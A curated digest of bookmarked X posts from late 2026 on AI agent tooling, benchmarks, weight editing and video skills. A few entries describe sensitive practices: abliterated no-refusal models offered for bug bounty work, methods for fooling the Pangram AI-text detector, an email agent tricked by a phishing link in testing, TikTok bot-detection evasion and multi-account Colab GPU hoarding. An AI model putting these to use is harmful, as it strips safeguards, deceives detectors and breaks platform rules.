  - **Essence:** Athrix benchmarks five computer-use tools on 40 real desktop tasks (forms, icons, tiny buttons, a calculator, a text editor) on one Ubuntu desktop, 8-core CPU and no GPU, checked against real app state. Tasks completed: Cua Driver 90% (36 of 40), agent-desktop 88% (35), UI-TARS 82% (33), OmniParser 52% (21), Open Interpreter 32% (13). Median time per action: agent-desktop 471 ms, Cua 1.1 s, Open Interpreter 2.8 s, OmniParser 53.6 s, UI-TARS 88.8 s. Said done but nothing happened: Cua 0 of 42, agent-desktop 1, OmniParser 1, UI-TARS 7, Open Interpreter 29. Peak memory: agent-desktop 90 MB, Cua 142 MB, Open Interpreter 1.41 GB, OmniParser 11.25 GB, UI-TARS 17.69 GB. The thread notes UI-TARS …
  - **Takeaway:** Accessibility-tree tools beat vision models on speed, memory and honest 'done' reports in this CPU-only test. See the two agent-desktop entries.
  - 🏷 computer-use, benchmark, agent-desktop, cua, ui-tars
- **[Weight-Space Programming: GPT-6 Astra edits 0.016% of Qwen3.5-0.8B weights to lift math](https://x.com/rikiyatakehi/status/2117313742891327994)** ⭐  
  `Rikiya Takehi` · `2026-11-02` · `2.4K replies · 13K reposts · 55.9K likes · 36.3K bookmarks …`
  - **Essence:** An MIT CSAIL team (Rikiya Takehi, Jayden Teoh, Alex Zhang, Omar Khattab) reports that a frontier LLM can read and write neural network weights directly. From raw weights alone, GPT-6 Astra named four game policies (Breakout, Pong, Pac-Man, Freeway). Given one failed trace, it fixed a PPO car policy that was stuck on a ramp by editing 3.5% of the weights, reaching 100% success. It wrote a Breakout network from scratch that beat PPO baselines trained for hundreds of millions of steps. Asked to improve Qwen3.5-0.8B at math, it found the reasoning-loop problem that Qwen's own model card warns about and edited 0.016% of the weights, with no gradients and no training. MATH-500 went from 7.9% to …
  - **Takeaway:** An early but striking result for model editing without training. Read the blog and wait for the benchmark before you trust the claim on other models.
  - **Try it:** [rikiyat.github.io/blog/weight-space-programming](https://rikiyat.github.io/blog/weight-space-programming/) · [huggingface.co/RikiyaT/Qwen3.5-0.8B-weight-space-pro …](https://huggingface.co/RikiyaT/Qwen3.5-0.8B-weight-space-programming) · [github.com/RikiyaT/lm_understand-logs](https://github.com/RikiyaT/lm_understand-logs)
  - 🏷 research, weights, interpretability, qwen, model-editing
- **[Claude Code with Opus 5.5 edited a 10-minute vlog from 58 minutes of clips](https://x.com/levelsio/status/2116959423117857026)** ⭐  
  `2026-11-01` · `111 replies · 199 reposts · 2.1K likes · 3K bookmarks · …`
  - **Essence:** levelsio copied DJI clips into a folder, opened Claude Code there and asked for a 10-minute vlog for X and YouTube. It cut 58 minutes across 14 clips down to 10, with a few manual fixes. He did not ask for the method and learned it only when Sam Parr asked how he edited. The agent transcribed speech with mlx-whisper (Whisper large-v3-turbo on the MacBook GPU through MLX), pulled video frames every few seconds into contact-sheet grids so it could see each clip, used a SpeechBrain ECAPA voice-matching model to tell his voice from others, and made thumbnails with OpenCV and the YuNet face detector. The edit is a JSON list of cuts (clip, start, end) picked from transcripts and frame grids. …
  - **Takeaway:** A concrete recipe for agent video editing from local models and a JSON cut list. See the related ffmpeg-skill and Opus video entries.
  - 🏷 claude-code, video-editing, whisper, opencv, opus-5-5
- **[Have the agent build its own repo CLI: 40k tokens and 30s down to 2k tokens and 5s](https://x.com/jmwind/status/2116513031077384391)** ⭐  
  `Jean-Michel Lemieux` · `2026-10-31` · `51 replies · 38 reposts · 1.2K likes · 2.1K bookmarks · …`
  - **Essence:** Jean-Michel Lemieux says his agent built its own CLI. Getting oriented used to cost about 40k tokens, 6 file reads and 30 seconds. It now costs one command, 2k tokens and 5 seconds. The image holds the prompt: review all session transcripts for the repo, list the questions, lookups, file reads and commands repeated across sessions, then build ./bin/agent-cli, a tiny CLI that answers them from one place. Every script or command run more than once becomes a subcommand with its own --help, terse output written for the agent, a --json flag and no new dependencies. Add a line to agents.md to use agent-cli first, and show a before and after list. In the thread he says new commands are added on …
  - **Takeaway:** A cheap, repeatable way to cut orientation cost. Keep it fresh with the weekly rerun and prune the leftovers.
  - 🏷 agents, cli, token-cost, agents-md, workflow
- **[Cloudflare cut its AI code-review inference bill 68% with prompt caching and model routing](https://x.com/Cloudflare/status/2112280767308918908)** ⭐  
  `Cloudflare` · `2026-10-19` · `40 replies · 77 reposts · 992 likes · 1.8K bookmarks · 160K …`
  - **Essence:** Cloudflare says the cost per run of its AI code reviewer doubled, so the team dug into token usage to find out why. Prompt caching and intelligent model routing cut the inference bill by 68% and sped up reviews. The post links a Cloudflare blog article about being obsessive about inference optimization. Replies add that tokens per review tripled and cost still fell, which shows cheaper models can do the job, and that another large saving may come from code mode or an equivalent. This is an unusually concrete cost write-up from a production system, close to the vault's inference-engineering plan.
  - **Takeaway:** A real production case for prompt caching and routing as cost levers. Read the full blog post for the method.
  - **Try it:** [blog.cloudflare.com/obsessive-inference-optimization …](https://blog.cloudflare.com/obsessive-inference-optimization/)
  - 🏷 inference, prompt-caching, model-routing, cost, cloudflare
- **[Eight GitHub repos for making videos with Opus 5.5](https://x.com/KinGao476942/status/2112729924943634602)**  
  `Kin` · `2026-10-21` · `144 replies · 1.2K reposts · 9.2K likes · 24.5K bookmarks · …`
  - **Essence:** Kin lists eight repos for video work with Opus 5.5. 1) awesome-opus5-5-videos (about 7,100 stars): viral videos with their prompts. 2) lemo-opuscar (about 4,400): a Claude Code skill with 51 code short-film styles. 3) pdoom-video (about 3,000): a lyrics karaoke music video that renders 4K60 locally. 4) PDoomVideo (about 2,300): source for another video of the same song, to compare with 3. 5) mg-styles-15 (about 1,400): 15 motion-graphics styles with clips, prompts and code. 6) ClaudeAnimationBase (about 1,300): a starter pack for hand-drawn character animation with 31 expressions. 7) awesome-claude-5-5-videos (about 560): video workflows, 301 of them Opus-specific. 8) opus-video-prompts …
  - **Takeaway:** A ready map of the Opus video ecosystem. Start with the prompt collections, and keep local copies.
  - **Try it:** [github.com/yihui-dev/awesome-opus5-5-videos](https://github.com/yihui-dev/awesome-opus5-5-videos) · [github.com/lemomo-ai/lemo-opuscar](https://github.com/lemomo-ai/lemo-opuscar) · [github.com/Vincentwei1021/mg-styles-15](https://github.com/Vincentwei1021/mg-styles-15) · [github.com/athemeroy/awesome-claude-5-5-videos](https://github.com/athemeroy/awesome-claude-5-5-videos)
  - 🏷 opus-5-5, video-generation, claude-code, motion-graphics, awesome-list
- **[An agent warms up a US TikTok account daily from a cron job on a cloud phone](https://x.com/yaa_priya/status/2112438664760606720)** 🎬  
  `Priya` · `2026-10-20` · `13 replies · 19 reposts · 223 likes · 339 bookmarks · 17.2K …`
  - **Essence:** Priya says her agent warms up a US-based TikTok account every day, and she can turn the whole process into a cron job with one command to the agent. In the thread she says the workflow runs on Mobilerun, a cloud phone service (mobilerun.ai), that it can also run on a real device, and that her 4-month-old account still works because good infrastructure keeps TikTok from detecting it. Replies are doubtful: one says TikTok is very good at spotting bots and will shadow-ban the profile, and another asks whether it will trigger bot checks. Automated engagement can also break the platform's rules.
  - **Takeaway:** An example of agents driving a phone on a schedule. The account-warming use is risky and may violate platform terms.
  - **Try it:** [mobilerun.ai](https://mobilerun.ai/)
  - 🏷 agents, cloud-phone, tiktok, cron, automation
- **[Prompt turns 60 days of agent mistakes into lint rules, tests and types](https://x.com/LimestoneHQ/status/2122729186083381459)** ⭐  
  `Limestone Digital` · `2026-11-17` · `2 replies · 23 likes · 89 bookmarks · 8.1K views`
  - **Essence:** Limestone Digital shares a Claude Code prompt that audits your agent's repeat mistakes. It finds agent-authored PRs from the last 60 days (AI co-author trailer, bot author, AI label or a 'Generated with Claude Code' line). It then reads their review comments, reverts, CI failures and fix PRs within 14 days, plus the lines added to CLAUDE.md or AGENTS.md. It groups mistakes seen at least twice. For each group it picks the strongest fix. The order is a type or schema, a lint rule or CI check, a test the agent must run before it says done, a scoped rule with a reason, and last, human review. A fresh subagent acts as judge and re-opens every cited PR. The prompt ends with a table and diffs …
  - **Takeaway:** A reusable audit prompt that makes CLAUDE.md shorter. Read the commands it runs, because it reads PRs through the gh CLI.
  - **Try it:** [thefoundation.limestonedigital.com/ai-transformation …](https://thefoundation.limestonedigital.com/ai-transformation-operations)
  - 🏷 claude-md, prompts, lint-rules, ci, agent-mistakes
- **[0xSero says an open-source inference-optimisation skill made him over $100K](https://x.com/0xSero/status/2122484978730852641)** ⭐  
  `0xSero` · `2026-11-17` · `73 replies · 155 reposts · 2.7K likes · 4.7K bookmarks · …`
  - **Essence:** 0xSero says he made at least $100,000 with an inference-optimisation skill and open-sources it (sybil-solutions/inference-optimisation-skill). His thread says the skill works, and advises you to offer inference tuning as a service on whatever machines people have, then open-source the result and post about it. A third post links local-ai-registry, a registry with one validated recipe per machine. Replies say it helped a laptop. One asks how it compares with human optimisation. Another asks for his DeepSeek V4.1 Flash SGLang settings on 4x H200, because the reader is stuck at 189 tokens per second at concurrency 1.
  - **Takeaway:** Close to the vault's inference-engineering plan. The $100K claim is unproven. The repo and the registry are the useful parts.
  - **Try it:** [github.com/sybil-solutions/inference-optimisation-sk …](https://github.com/sybil-solutions/inference-optimisation-skill) · [github.com/sybil-solutions/local-ai-registry](https://github.com/sybil-solutions/local-ai-registry)
  - 🏷 inference, optimisation, sglang, local-ai, skills
- **[Orion: gaze-prediction model claims 31% faster computer use and 2x more UX bugs found](https://x.com/_ryanlin10/status/2122374141131002087)** 🎬  
  `Ryan Lin` · `2026-11-16` · `61 replies · 123 reposts · 2.2K likes · 2.1K bookmarks · …`
  - **Essence:** Ryan Lin introduces Orion, a foundation model that predicts where a person looks. It trains on real eye-tracking data, 20x more than earlier saliency models. His thread gives these claims: it finds twice as many UX bugs as frontier models when you connect PostHog session replays at app.paradigmmachines.ai. It cuts computer-use model call time by 31% and image tokens by 66% by magnifying the predicted gaze area and shrinking the rest, with no measurable loss in task success. It triples decision rate in a VLM drone control task, which finished a drone race. It also helps auto-zoom in launch videos and flags dashcam hazards. It cuts computer-use prompt-injection attacks by 96% by flagging …
  - **Takeaway:** Interesting for cutting screenshot tokens in computer-use agents. All figures come from the authors, so test on your own tasks.
  - **Try it:** [app.paradigmmachines.ai](https://app.paradigmmachines.ai/) · [app.paradigmmachines.ai/docs/api](https://app.paradigmmachines.ai/docs/api)
  - 🏷 gaze, computer-use, vlm, ux-bugs, prompt-injection
- **[codehygiene: a tiny 'model' compiled straight into weights, with no training](https://x.com/brianbellx/status/2121973517273153540)**  
  `brian` · `2026-11-15` · `17 replies · 25 reposts · 605 likes · 799 bookmarks · 42.3K …`
  - **Essence:** Brian posts codehygiene, a weight-space compiled model for code readability and hygiene. He says it has 428K ternary (1.58-bit) parameters, no gradients and no training, runs in 10 ms on a CPU, and installs with npx skills add brianbell-x/codehygiene -g. He says the file is 11 KB, and the repo card says 33 KB. A second post says the whole training run is one script, compile.py, which takes 1.5 seconds on a laptop with no dataset and no GPU and writes all 569,662 weights. So retraining means edit, run, eval. The two posts give different parameter counts, so check the repo. Replies ask whether the AI wrote the weights by hand (he says yes). Others say the word model is stretched for a skill. …
  - **Takeaway:** Treat it as a compiled rule set more than a trained model. Read compile.py before you trust the output. See also the weight-editing entry in this batch.
  - **Try it:** [github.com/brianbell-x/codehygiene](https://github.com/brianbell-x/codehygiene) · [github.com/jkomyno/nits](https://github.com/jkomyno/nits) · [x.com/brianbellx/status/2122517293582410041](https://x.com/brianbellx/status/2122517293582410041) · [x.com/jkomyno/status/2122419175453032471](https://x.com/jkomyno/status/2122419175453032471)
  - 🏷 weight-space, ternary, code-quality, skills, cpu
- **[Three ways to beat Pangram: Wikipedia sentences, structure transfer, adversarial RL](https://x.com/archived_videos/status/2121804512272814548)**  
  `archivedvideos` · `2026-11-15` · `72 replies · 211 reposts · 10.7K likes · 4.9K bookmarks · …`
  - **Essence:** Three bookmarked posts show weaknesses in AI-text detectors. First, archivedvideos says you can ask Claude to download Wikipedia and write articles using only sentences from it, and Pangram scores the result as 100% human. A reader reproduced it. Critics say it cannot make novel arguments. Second, ampdot releases a writing-scaffold MCP prompt library that uses the structure of another text, such as an NTSB report, as a scaffold. With retries, up to 96% of prompts from WildChat score as Human, Mixed or AI-assisted. The eval exploits the fact that Pangram struggles with text that mixes AI and non-AI parts. The public endpoint logs the topics people use. Third, Julian Harris points to an …
  - **Takeaway:** Detectors are weak, so do not use one alone for grading or hiring decisions. Read the full report and the eval repo for the method.
  - **Try it:** [writing-scaffold-mcp.google.org.ag/pangram-miss-benc …](https://writing-scaffold-mcp.google.org.ag/pangram-miss-benchmark.html) · [github.com/ampdot-io/ai-detection-eval](https://github.com/ampdot-io/ai-detection-eval) · [github.com/EdisonScientific/prime-rl-adversarial-pap …](https://github.com/EdisonScientific/prime-rl-adversarial-paper/tree/main) · [x.com/amplifiedamp/status/2122300505951293802](https://x.com/amplifiedamp/status/2122300505951293802)
  - 🏷 pangram, ai-detection, writing, adversarial, wikipedia
- **[A stack: Fable 5.2 plans with /grill-me, Opus 5.5 subagents build, Cloudflare CLI hosts](https://x.com/EXM7777/status/2120856056977113363)**  
  `Machina` · `2026-11-12` · `46 replies · 45 reposts · 1.3K likes · 1.5K bookmarks · …`
  - **Essence:** Machina shares a compact stack. Fable 5.2 on high effort runs /grill-me, then /to-spec and /to-tickets. Opus 5.5 subagents on medium effort run /implement. The Cloudflare CLI handles hosting and the database. Replies say the Cloudflare CLI is the real insider choice. One adds a deep-opinion skill and a delegation skill in Fable 5.2. Several readers say grill-me before the spec is the part they will copy, because they used to skip straight to building. One asks whether the grill step catches real problems or only slows work.
  - **Takeaway:** A good template for splitting plan and build across two models. Test whether the grill step pays off on your tasks.
  - 🏷 fable-5-2, opus-5-5, cloudflare, workflow, subagents
- **[Plurai simulation plugin: test an email agent with 27 mock conversations before it goes live](https://x.com/mehulmpt/status/2120551495229939847)** ⭐  
  `Mehul Mohan` · `2026-11-11` · `10 replies · 2 reposts · 32 likes · 12 bookmarks · 3.3K …`
  - **Essence:** Mehul Mohan tested his business inbox agent before he trusted it. A prompt that said be careful with links did not stop the model from opening a fake Google sign-in link. He used Plurai's Claude Code plugin: add plurai-ai/plurai-plugins, install plurai-simulation, then run /plurai-simulation:simulate. It reads the code, maps every tool and swaps real-world tools such as send_email for mocks. It writes 9 scenarios and runs each 3 times. On DeepSeek V4.1 Flash, 19 of 27 conversations passed and 8 gaps showed up. On DeepSeek V4 Pro, 21 of 27 passed and the phishing scenario passed 3 of 3. After he applied the top three fixes, Flash passed 22 of 27. His real setup opens links in a stripped …
  - **Takeaway:** A good pattern: mock the tools, run each scenario three times, and keep a human on Send. The vendor benefits from the test.
  - **Try it:** [www.plurai.ai](https://www.plurai.ai/)
  - 🏷 agent-testing, simulation, phishing, claude-code, deepseek
- **[Editing weights instead of training: Deletion Tuning, a decision-model edit and autorsi](https://x.com/Jacklu_me/status/2120217064073830401)** 🎬 ⭐  
  `Jack Lu ✈️ NeurIPS 26` · `2026-11-10` · `81 replies · 341 reposts · 2.4K likes · 2.3K bookmarks · …`
  - **Essence:** Three posts on changing a model by editing its weights. Jack Lu's Deletion Tuning (NeurIPS 2026) zeroes under 0.1% of weights. A 30 MB binary mask matches full fine-tuning on a 30B mixture-of-experts model, forgets less than full fine-tuning and LoRA, and works with RL, SFT and self-distillation. Masks can be stored, swapped and possibly merged. Union of masks keeps accuracy in early runs. Paper arxiv 2611.10866, with code and masks on Hugging Face. Nandakishor edited Qwen3.5-0.8B weights directly from a decision model fitted on 300 examples. Tool-use decisions went from 18% to 98% in 3 ms with no training, and maths did not improve. Samuel Ekpe shares autorsi, a library for bounded weight …
  - **Takeaway:** Fits the vault's model-internals reading. The deletion paper is the best sourced. Treat the other two claims as author claims.
  - **Try it:** [arxiv.org/abs/2611.10866](https://arxiv.org/abs/2611.10866) · [github.com/agentic-learning-ai-lab/deleting-weights](https://github.com/agentic-learning-ai-lab/deleting-weights) · [huggingface.co/Jacklu0831/deletion-tuning-masks](https://huggingface.co/Jacklu0831/deletion-tuning-masks) · [github.com/geniusgeek/autorsi](https://github.com/geniusgeek/autorsi)
  - 🏷 weight-editing, deletion-tuning, fine-tuning, continual-learning, masks
- **[Free no-refusal models for bug bounty: MiniMax M3.1 Flash and nodecode Cyber v1](https://x.com/ide9x/status/2119986387638497519)**  
  `DestroyerX` · `2026-11-10` · `24 replies · 76 reposts · 2K likes · 1K bookmarks · 83.4K …`
  - **Essence:** Two posts about free models for bug bounty work. IDE9X recommends MiniMax M3.1 Flash, now free in OpenCode, and says Flash finds bugs that DeepSeek misses. His order is DeepSeek v4.1 Flash, then MiniMax M2.6 Flash. Replies name GLM 5.3 abliterated as another favourite, and one asks about a rate limit after 10 minutes. The second post, by painn_x, announces nodecode Cyber v1, an abliterated DeepSeek v4.1 Flash with no refusals, 1M context (262K on the free tier), EU hosting and no stored prompts. To get a free key you create an account, pay $2 to unlock the paid tier as a bot filter, grab a key and run nodecode login. The free tier was limited in time and the author expected it to end around …
  - **Takeaway:** Use no-refusal models only for authorised testing. Treat the nodecode claims about privacy and price as unverified.
  - **Try it:** [nodecode.ai](https://nodecode.ai/) · [github.com/nodecode-ai/nodecode](https://github.com/nodecode-ai/nodecode) · [x.com/painn_x/status/2118645833759379667](https://x.com/painn_x/status/2118645833759379667)
  - 🏷 bug-bounty, minimax, deepseek, abliterated, opencode
- **[HyperFrames claims its reverse-any-video skill is 20x faster than REA-Video](https://x.com/Rames_Jusso/status/2122465287354409304)** 🎬  
  `James Russo` · `2026-11-09` · `67 replies · 188 reposts · 3.2K likes · 5.4K bookmarks · …`
  - **Essence:** Rames Jusso of HyperFrames compares its reverse-any-video skill with REA-Video, the skill in the quoted Riley Brown post, where Claude downloads a YouTube video and analyses every frame to extract the editing style. The post claims 81 seconds against 1,595 seconds, about 20x faster, and a similarity score (SSIM) of 0.96 against 0.78. Install with npx skills add heygen-com/hyperframes. Replies in the thread say it works best with Opus 5.5 or Fable 5.2 and works inside Grok bot. Other readers ask for the repo link, which model to use, and whether 8 GB of RAM is enough. This is the vendor's own benchmark. See X-254.
  - **Takeaway:** A useful pair of skills to compare. Run both on one video before you trust the benchmark.
  - **Try it:** [github.com/heygen-com/hyperframes](https://github.com/heygen-com/hyperframes)
  - 🏷 hyperframes, reverse-engineering, video, skills, ssim
- **[stickman-video-director: a free repo that turns a script into faceless YouTube videos](https://x.com/gremlin0x/status/2118648972135039134)**  
  `Bankai Sauce` · `2026-11-06` · `153 replies · 44 reposts · 759 likes · 780 bookmarks · …`
  - **Essence:** Bankai Sauce offers a repo for faceless YouTube channels that he says removes 90% of production issues for short, long and ultra-long videos. The repo, kaomei/stickman-video-director, turns a script into animated stickman videos and automates visuals, voiceover, captions and sound effects. It is free and open source. In his thread he says any art style works if you give a reference, because the point is to copy the workflow. He says Codex is best because it has unlimited image generation, and Claude can assemble the video if you make the images elsewhere. Most replies ask for the link or say his DMs are closed.
  - **Takeaway:** The workflow matters more than the stickman style. Faceless channels depend on platform policy for AI content.
  - **Try it:** [github.com/kaomei/stickman-video-director](https://github.com/kaomei/stickman-video-director)
  - 🏷 youtube, stickman, video-generation, workflow, faceless
- **[gorg.ai/code clones a launch video in 54 minutes from one prompt](https://x.com/coderpr0grammer/status/2125386567414165779)** 🎬  
  `Daniel Martinez` · `2026-11-25` · `17 replies · 16 reposts · 574 likes · 1,025 bookmarks · …`
  - **Essence:** Daniel Martinez posts a video that his tool, gorg.ai/code, made as a clone of a launch video (the quoted post, by Gohar, says launch videos are now non-negotiable). He says it took 54 minutes and one prompt. In replies he says the tool finds the assets by itself, and that it is free with a Claude plan. A hosted version is usage-based and works with iMessage. One reply says cloning is easy and original work with taste is hard. He answers that a few examples plus your brand give good output. One reader notes the site shows no pricing.
  - **Takeaway:** Prompt-driven launch-video clones work, but readers doubt the taste and originality. Pricing is unclear.
  - **Try it:** [gorg.ai/code](https://gorg.ai/code)
  - 🏷 video-generation, launch-video, claude-code, clone
- **[A tiny on-device model reads user mood from cursor movement](https://x.com/Jakubantalik/status/2125273238414721460)** 🎬  
  `Jakub Antalik` · `2026-11-24` · `203 replies · 291 reposts · 4,946 likes · 4,282 bookmarks · …`
  - **Essence:** Jakub Antalik built a small on-device model for React that reads user emotion from cursor movement, speed and clicks. It detects confusion, frustration and when a user is lost, and he suggests it for generative or adaptive UI. The beta is free at libraries.dev/mood-recognition. In the thread he says it trains on real user sessions, a test flow that tracked behavior, and simulated data. It does not detect happiness yet, and neutral is the default. Lost-state detection counts visited pages, interactions per page and going back. He says he needs more data. The top reply jokes that jittery mouse movement and spam clicks would confuse it. The post has 4.9K likes and 4.3K bookmarks.
  - **Takeaway:** A concrete example of behavior signals driving adaptive UI. Limits: small training data and no happy state yet.
  - **Try it:** [libraries.dev/mood-recognition](https://libraries.dev/mood-recognition)
  - 🏷 on-device-ai, adaptive-ui, react, user-behavior
- **[Save agent traces to Hugging Face, then fine-tune smaller models on them](https://x.com/NielsRogge/status/2124925928606445693)** ⭐  
  `Niels Rogge` · `2026-11-23` · `1 reply · 2 reposts · 21 likes · 34 bookmarks · 1,867 views`
  - **Essence:** Niels Rogge links the Hugging Face guide on agent traces. His advice: if you run agent work with frontier models, save the traces to Hugging Face. Later you can fine-tune smaller and cheaper open models on them. He names Qwen3.5 4B, Qwen 3.8 and Inkling-2 Mini. He says this saves a lot of money and runs fast, and a tutorial is coming. One reply asks about the missing reasoning traces from closed frontier models. The capture has no answer.
  - **Takeaway:** A cheap route from frontier-model agent logs to a smaller model. The missing reasoning traces are the open question.
  - **Try it:** [huggingface.co/docs/hub/en/agent-traces](https://huggingface.co/docs/hub/en/agent-traces)
  - 🏷 agent-traces, fine-tuning, distillation, huggingface
- **[weaponized-curiosity: an open-source research skill for Codex and Claude Code](https://x.com/PariharCodes/status/2124987196709245394)**  
  `Ayush Codes` · `2026-11-23` · `10 replies · 28 reposts · 670 likes · 1,027 bookmarks · …`
  - **Essence:** Ayush Codes turned a research method into an open-source skill for Codex and Claude Code. The post quotes Archie Sengupta, who describes the method: have a strong model run a very large number of web searches, then think from first principles using research findings, failures, tech blogs and articles from a recent window. The repo is ayushrajsinghparihar/weaponized-curiosity, and a listing is on innernet.live. He asks people to star it, fork it and open issues. Replies are short praise. One reader plans to extend it with their own tool suite.
  - **Takeaway:** A packaged deep-research prompt as a skill. Check the repo before you trust the method.
  - **Try it:** [github.com/ayushrajsinghparihar/weaponized-curiosity](https://github.com/ayushrajsinghparihar/weaponized-curiosity) · [innernet.live/skills/ayushrajsinghparihar-weaponized …](https://innernet.live/skills/ayushrajsinghparihar-weaponized-curiosity)
  - 🏷 research, skills, codex, claude-code
- **[pstack prompt: make a repo remove its repeat mistakes (13 PRs, 470 comments deleted)](https://x.com/RayFernando1337/status/2124222002076733869)** ⭐  
  `Ray Fernando` · `2026-11-21` · `40 replies · 105 reposts · 2,054 likes · 5,558 bookmarks · …`
  - **Essence:** Ray Fernando shares a prompt that asks an agent to use /poteto-mode on a repo. The agent finds the mistakes that agents and humans repeat (git log, past bug fixes, review comments), then makes each one impossible. The order: architecture first, then types, then a lint whose error names the fix, then a test. It deletes comments that restate code, writes formal models that replay past bugs and runs them in CI, and replaces tests that pin implementation with those models plus real DB and e2e tests. It keeps every test that guards security or legal behavior, and ships one verifiable PR per step. He ran it on an e-signature app with Opus 5.5 in Claude Code. Result: 13 PRs. About 470 comments …
  - **Takeaway:** One of the most complete prompts for hardening a repo with an agent. It needs a repo with history to mine.
  - 🏷 agents, tla-plus, testing, typescript, code-hygiene
- **[A 0.62GB LoRA for the MiniMax H3 video model, trained on adult videos](https://x.com/alizeh_ai/status/2123720008639578585)**  
  `Alizeh` · `2026-11-20` · `72 replies · 225 reposts · 3,183 likes · 8,047 bookmarks · …`
  - **Essence:** Alizeh posts a free LoRA for the MiniMax H3 video model on Hugging Face (Sentinel7/h3). It is described as v3 'extreme realism' in one 0.62GB safetensors file, trained on almost 1,000 adult videos, with 91K downloads and no trigger word. Creator settings: euler, 18 steps, shift 12. It also works with a turbo LoRA, at your turbo step count. Replies add three points. It is only a LoRA, so you need the base H3 model, and the base sets the VRAM need. A .safetensors file holds weights and cannot run code, but .ckpt and .pt files can. One reader doubts the claims. Another asks who gave consent for the training data, and the author agrees that file size does not answer that.
  - **Takeaway:** Adult-content model with open consent questions. Low priority. Keep only if you track video LoRAs.
  - **Try it:** [huggingface.co/Sentinel7/h3](https://huggingface.co/Sentinel7/h3)
  - 🏷 video-generation, lora, huggingface, adult-content
- **[HUMANS.md: a file that tells your coding agents how to work with you](https://x.com/neerajjj6785/status/2123337246430650809)** ⭐  
  `Neeraj` · `2026-11-19` · `45 replies · 68 reposts · 1,079 likes · 1,926 bookmarks · …`
  - **Essence:** Neeraj calls humansmd.dev the work of a genius (1,079 likes, 193K views). The site proposes HUMANS.md: one file at ~/.humans/HUMANS.md that your coding agents read at session start. It says how to write to you, when to ask you to decide and when to interrupt you. AGENTS.md is for your codebase and HUMANS.md is for you. The spec is a draft (0.3). Plugins exist for Claude Code, Codex, Devin and OpenCode, and a CLI loads your profile. Replies are mostly generic praise, and one reader asks why the comments are all bots.
  - **Takeaway:** A per-person counterpart to AGENTS.md. Early draft, but easy to try.
  - **Try it:** [humansmd.dev](https://humansmd.dev/)
  - 🏷 humans-md, agents-md, agent-config, claude-code
- **[No-comment-pilled: have an agent find comments that excuse hacks, then fix the code](https://x.com/BowTiedDevil/status/2123202078239777244)** ⭐  
  `BowTiedDevil` · `2026-11-18` · `20 replies · 11 reposts · 565 likes · 807 bookmarks · 39.9K …`
  - **Essence:** BowTiedDevil says poteto convinced him to stop writing comments. He asked an agent to read all code comments and find the ones that describe workarounds, second sources of truth, hacks, ignored errors, hand-rolled retries and reasons to skip documented standards. The agent added 46 cleanups to the backlog. His prompt, for a Rust core: find comments that describe a workaround or special case, fix the code in place, then remove the comment that justified the old design. He says: fix the code first, then delete the comment. His backlog tool is ergo (sandover/ergo). Replies add cautions. One developer ran a similar prompt on a monorepo of about 335K lines. Deleting comments that excuse code was …
  - **Takeaway:** A strong prompt, with a tested warning: do not delete comments that explain a real workaround.
  - **Try it:** [github.com/sandover/ergo](https://github.com/sandover/ergo)
  - 🏷 code-comments, agents, refactoring, code-hygiene
- **[Self-improving MCP: add a submit_feedback tool and let Claude open the PR](https://x.com/matt_ambrogi/status/2122722680784687600)** ⭐  
  `Matt Ambrogi` · `2026-11-17` · `86 replies · 84 reposts · 1,295 likes · 1,903 bookmarks · …`
  - **Essence:** Matt Ambrogi explains how to make an MCP server improve itself. Add a submit_feedback tool to your MCP. The agent that uses your MCP writes a detailed issue with a proposed fix. Send it to an internal Slack channel. Tag Claude in that channel to open a PR when you agree with the change. He says the reports are usually plain, such as 'you can't filter X by Y', and you can choose to ignore them. The tool is only a function that you expose. Replies add experience: Upstash does the same, another team added a goal field so they can see what the user tried to do, and one MCP has received over 75 feedback requests. Others warn about risk. A feedback gate still opens a door for prompt injection …
  - **Takeaway:** A cheap feedback loop for MCP servers. Add a goal field, and gate the PR step against prompt injection.
  - 🏷 mcp, feedback-loop, slack, claude, agents
- **[Unhobbling agent harnesses: Anthropic's anti-patterns and the harness-audit command](https://x.com/ClaudeDevs/status/2130377920824877172)** ⭐  
  `ClaudeDevs` · `2026-12-08` · `379 replies · 1,351 reposts · 13.8K likes · 27.1K bookmarks …`
  - **Essence:** ClaudeDevs posts a blog by Lance Martin (8 Dec 2026, 8-minute read) about harness anti-patterns that limit Claude. The blog also gives two commands, harness-audit and prompt-audit, in the claude-api skill. They find and fix the problems. The four themes are: patch a gap Claude no longer has, tell Claude how to solve problems, hide or distort resource signals, and add or remove structure. The first example is the 'verification ritual', such as 'double-check your work'. Opus 5 and later models check their own work without a request, so Anthropic now recommends removal. On a support-desk benchmark, a ritual told Opus 5.5 to look up an order again. It raised cost by about 23% per ticket and …
  - **Takeaway:** Remove old verification and review steps from your prompts, and test the cost change. Run harness-audit on your own agent.
  - **Try it:** [claude.dev/blog/unhobbling-agent-harnesses](https://claude.dev/blog/unhobbling-agent-harnesses/)
  - 🏷 claude, agents, harness, prompt-engineering, skills
- **[An agent trained cadence-9b in 24 hours and claims it beats Slashy's Prose on slopbench](https://x.com/AbhishekEswaran/status/2129988558354280921)**  
  `Abhishek Eswaran` · `2026-12-07` · `75 replies · 89 reposts · 2,139 likes · 2,502 bookmarks · …`
  - **Essence:** Slashy Labs launched Prose, a writing model, on 3 Dec. Abhishek Eswaran says Prose is not open to everyone. He gave an agent called neon one goal: build a model better than Prose. Neon chose a 9B model that fits his GPU. It did the data curation and the SFT and DPO training, and the model was ready after 24 hours. He says cadence-9b on Hugging Face beats Prose on its own slopbench and scores better on Pangram and GPTZero. In follow-ups he says he has no money for more compute. He says he did an experiment on autonomous ML research and meant no harm to the startup. Neon wrote only scripts on the GPU, so there is no repo. Replies doubt the result. One user tested it locally, and every test …
  - **Takeaway:** A claim of fully autonomous model training, with no independent check. Run the detectors yourself before you trust the scores.
  - **Try it:** [huggingface.co/abhisheke203/cadence-9b](https://huggingface.co/abhisheke203/cadence-9b)
  - 🏷 autonomous-research, fine-tuning, writing-model, slopbench, pangram
- **[colab-fleet: headless Colab sessions that train on A100s across four accounts](https://x.com/woodchipdaddy/status/2129859074619760924)**  
  `Jared Smith` · `2026-12-07` · `7 replies · 2 reposts · 66 likes · 159 bookmarks · 4,949 …`
  - **Essence:** Benjamin Marie says he has more than 3,000 Colab compute units on a Google AI Ultra plan. He cannot use them, because all G4 and H100 GPUs are booked. Some units will expire soon. Jared Smith answers with colab-fleet on GitHub (ratacat/colab-fleet), a fleet of headless Colab sessions. He has four accounts and trains all day, mostly on A100 GPUs. He never clicks the button himself. Replies are hostile. Readers say bots that hold GPUs all day cause the shortage. One asks Google to ban such use. One asks why he does not use the official CLI. The post gives no setup detail, so the repo is the only source.
